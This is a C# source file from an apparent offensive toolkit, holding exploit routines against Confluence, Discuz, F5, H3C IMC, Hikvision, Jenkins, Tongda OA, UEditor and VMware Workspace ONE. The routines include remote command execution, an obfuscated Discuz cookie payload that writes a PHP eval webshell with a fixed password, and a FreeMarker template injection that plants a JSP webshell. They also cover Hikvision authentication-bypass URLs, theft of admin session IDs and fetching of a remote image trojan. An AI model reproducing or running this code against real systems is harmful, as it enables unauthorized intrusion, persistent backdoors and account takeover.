using System.Text;
using PlutoxShell.Builtin.Native.Infrastructure;

namespace PlutoxShell.Builtin.Native.Features.Poc;

public static partial class WebCatalog
{
    private static async Task<PocOutcome> ConfluenceAttackAsync(PocExecution execution)
    {
        var command = execution.Command();
        var response = await execution.GetAsync(ConfluencePrefix + PocText.UrlEncode(command) + ConfluenceSuffix,
            PocRules.Headers("Content-Type", "application/x-www-form-urlencoded", "Accept", "*/*")).ConfigureAwait(false);
        var output = response.Header("X-Cmd-Response");
        var matched = response.StatusCode == 302 && output.Length > 0;
        var outcome = PocOutcome.From(matched, matched ? "Confluence 已执行一次非交互命令" : "命令请求未获得预期输出响应头", response);
        outcome.Data["command"] = command;
        outcome.Data["command_output"] = output;
        outcome.Data["payload"] = response.Uri.ToString();
        return outcome;
    }

    private static async Task<PocOutcome> DiscuzAttackAsync(PocExecution execution)
    {
        var verified = await DiscuzVerifyAsync(execution).ConfigureAwait(false);
        if (!verified.Matched) return verified;
        const string shell = "eval(Chr(102).Chr(112).Chr(117).Chr(116).Chr(115).Chr(40).Chr(102).Chr(111).Chr(112).Chr(101).Chr(110).Chr(40).Chr(39).Chr(119).Chr(102).Chr(46).Chr(112).Chr(104).Chr(112).Chr(39).Chr(44).Chr(39).Chr(119).Chr(39).Chr(41).Chr(44).Chr(39).Chr(60).Chr(63).Chr(112).Chr(104).Chr(112).Chr(32).Chr(64).Chr(101).Chr(118).Chr(97).Chr(108).Chr(40).Chr(36).Chr(95).Chr(80).Chr(79).Chr(83).Chr(84).Chr(91).Chr(108).Chr(97).Chr(108).Chr(97).Chr(108).Chr(97).Chr(93).Chr(41).Chr(63).Chr(62).Chr(39).Chr(41).Chr(59))";
        var headers = PocRules.Headers("User-Agent", LinuxAgent, "Cookie",
            "GLOBALS[_DCACHE][smilies][searcharray]=/.*/eui; GLOBALS[_DCACHE][smilies][replacearray]=" + shell);
        var write = await execution.GetAsync("/viewthread.php?tid=1", headers).ConfigureAwait(false);
        var response = await execution.GetAsync("wf.php").ConfigureAwait(false);
        var matched = write.StatusCode == 200 && response.StatusCode == 200;
        var outcome = PocOutcome.From(matched, matched ? "Discuz wf.php 写入后可访问" : "写入请求或 webshell 访问未成功", response);
        outcome.Data["write_status"] = write.StatusCode.ToString();
        outcome.Data["webshell"] = execution.Url("wf.php");
        outcome.Data["password"] = "lalala";
        return outcome;
    }

    private static async Task<PocOutcome> F5AttackAsync(PocExecution execution) =>
        await F5CommandAsync(execution, execution.Command(), false).ConfigureAwait(false);

    private static async Task<PocOutcome> H3CAttackAsync(PocExecution execution)
    {
        var command = execution.Command();
        var body = WebPayloads.H3CPrefix + command;
        var response = await execution.SendAsync("POST", "/imc/javax.faces.resource/dynamiccontent.properties.xhtml", body).ConfigureAwait(false);
        var outcome = PocOutcome.From(response.StatusCode == 200, response.StatusCode == 200 ? "H3C IMC 命令请求返回 HTTP 200" : "H3C IMC 命令请求未返回 HTTP 200", response);
        outcome.Data["command"] = command;
        outcome.Data["payload"] = body;
        return outcome;
    }

    private static async Task<PocOutcome> Hikvision2017AttackAsync(PocExecution execution)
    {
        string[] paths = ["/Security/users?auth=YWRtaW46MTEK", "/onvif-http/snapshot?auth=YWRtaW46MTEK", "/System/configurationFile?auth=YWRtaW46MTEK"];
        var evidence = new StringBuilder();
        var accessible = 0;
        NativeHttpResponse? last = null;
        foreach (var path in paths)
        {
            last = await execution.GetAsync(path).ConfigureAwait(false);
            evidence.AppendLine("===== " + last.Uri + " =====").AppendLine("HTTP " + last.StatusCode + ", bytes=" + last.Length);
            if (last.StatusCode == 200 && last.Length > 0) accessible++;
            if (path.StartsWith("/Security/", StringComparison.Ordinal) || path.StartsWith("/System/", StringComparison.Ordinal))
                evidence.AppendLine(PocText.Excerpt(last.Text, 4000));
        }
        var outcome = PocOutcome.From(accessible > 0, $"三类未授权资源中 {accessible} 个返回 HTTP 200 非空内容", last);
        outcome.Response = PocText.Excerpt(evidence.ToString());
        outcome.Data["resources_accessible"] = accessible.ToString();
        return outcome;
    }

    private static async Task<PocOutcome> Hikvision2021AttackAsync(PocExecution execution) =>
        await Hikvision2021CommandAsync(execution, execution.Command(), "", false).ConfigureAwait(false);

    private static async Task<PocOutcome> JenkinsAttackAsync(PocExecution execution) =>
        await JenkinsCommandAsync(execution, execution.Command()).ConfigureAwait(false);

    private static async Task<PocOutcome> TongdaFakeAttackAsync(PocExecution execution)
    {
        var session = await TongdaSessionAsync(execution).ConfigureAwait(false);
        var outcome = PocOutcome.From(session.Matched, session.Matched ? "已获得可粘贴到浏览器 Cookie 的管理员 SESSIONID" : "未获得有效 SESSIONID", session.Response);
        outcome.Data["version"] = session.Version;
        outcome.Data["sessions"] = session.Cookie;
        return outcome;
    }

    private static async Task<PocOutcome> UeditorAttackAsync(PocExecution execution)
    {
        var image = execution.Option("image-url").Trim();
        if (!Uri.TryCreate(image, UriKind.Absolute, out var uri) || uri.Scheme is not ("http" or "https"))
            throw new InvalidOperationException("UEditor attack 必须显式提供 options.image-url，值为公网可访问的 ASPX 图片马 HTTP/HTTPS URL");
        var outcome = await UeditorFetchAsync(execution, image).ConfigureAwait(false);
        outcome.Detail = outcome.Matched ? "显式远程 ASPX 图片马已被 UEditor 抓取" : outcome.Detail;
        return outcome;
    }

    private static async Task<PocOutcome> Vmware22954AttackAsync(PocExecution execution)
    {
        var shell = execution.Option("shell-content", WebPayloads.VmwareShell);
        var saved = await execution.SaveShellIfRequestedAsync(shell).ConfigureAwait(false);
        var fileName = PocText.Token(7) + ".jsp";
        const string remoteDirectory = "/opt/vmware/horizon/workspace/webapps/SAAS/jersey/manager/api/images/2907/";
        var remoteFile = remoteDirectory + fileName;
        var escapedShell = shell.Replace("\"", "\\\"");
        var expression = "${\"freemarker.template.utility.ObjectConstructor\"?new()(\"java.io.FileOutputStream\",\"" + remoteFile
            + "\").write(\"freemarker.template.utility.ObjectConstructor\"?new()(\"java.lang.String\",\"" + escapedShell + "\").getBytes())}";
        var webShellPath = "/jersey/manager/api/images/2907/" + fileName;
        NativeHttpResponse? last = null;
        var evidence = new StringBuilder();
        foreach (var candidate in Vmware22954Paths)
        {
            last = await execution.GetAsync(candidate + PocText.UrlEncode(expression), PocRules.Headers("Host", "localhost")).ConfigureAwait(false);
            evidence.AppendLine("write " + last.Uri + " => HTTP " + last.StatusCode);
            var check = await execution.GetAsync(webShellPath, PocRules.Headers("Host", "localhost")).ConfigureAwait(false);
            evidence.AppendLine("check " + check.Uri + " => HTTP " + check.StatusCode);
            if (check.StatusCode != 200) { last = check; continue; }
            var outcome = PocOutcome.Yes("VMware JSP 写入后访问返回 HTTP 200", check);
            outcome.Response = PocText.Excerpt(evidence.AppendLine(PocText.Excerpt(check.Text, 2000)).ToString());
            outcome.Data["webshell"] = check.Uri.ToString();
            outcome.Data["remote_file"] = remoteFile;
            outcome.Data["shell_parameter"] = "cmd";
            if (saved.Length > 0) outcome.Data["shell_output"] = saved;
            return outcome;
        }
        var failed = PocOutcome.No("所有候选参数写入后均未获得可访问的 JSP", last);
        failed.Response = PocText.Excerpt(evidence.ToString());
        failed.Data["remote_file"] = remoteFile;
        if (saved.Length > 0) failed.Data["shell_output"] = saved;
        return failed;
    }
}
